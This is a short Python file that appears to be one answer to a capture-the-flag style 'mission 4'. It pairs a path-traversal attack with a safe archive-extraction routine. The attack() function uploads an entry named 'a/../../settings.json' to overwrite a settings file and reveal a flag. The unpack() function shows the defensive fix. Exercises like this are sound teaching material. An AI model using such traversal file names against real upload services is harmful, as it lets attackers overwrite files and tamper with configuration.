"""One answer for mission 4."""
import io
import pathlib
import zipfile

from missions.common import Refused, find_flag


def attack(target):
    # The filter looks at the start of the name. The way up comes later.
    target.upload({"a/../../settings.json": '{"show_key": true}'})
    return find_flag(target.status())


def unpack(data, folder):
    """Check the whole archive first. Only then write."""
    folder = pathlib.Path(folder).resolve()
    files, folders = {}, set()
    with zipfile.ZipFile(io.BytesIO(data)) as archive:
        for name in archive.namelist():
            place = (folder / name).resolve()
            if place == folder or not place.is_relative_to(folder):
                raise Refused("outside the folder")
            folders.update(place.parents)
            if name.endswith("/"):
                folders.add(place)
            else:
                files[place] = archive.read(name)     # tests the checksum
    if any(p in folders or p.is_dir() for p in files):
        raise Refused("a file where a folder is")
    if any(p.exists() and not p.is_dir() for p in folders):
        raise Refused("a folder where a file is")
    for place in folders:
        place.mkdir(parents=True, exist_ok=True)
    for place, content in files.items():
        place.write_bytes(content)
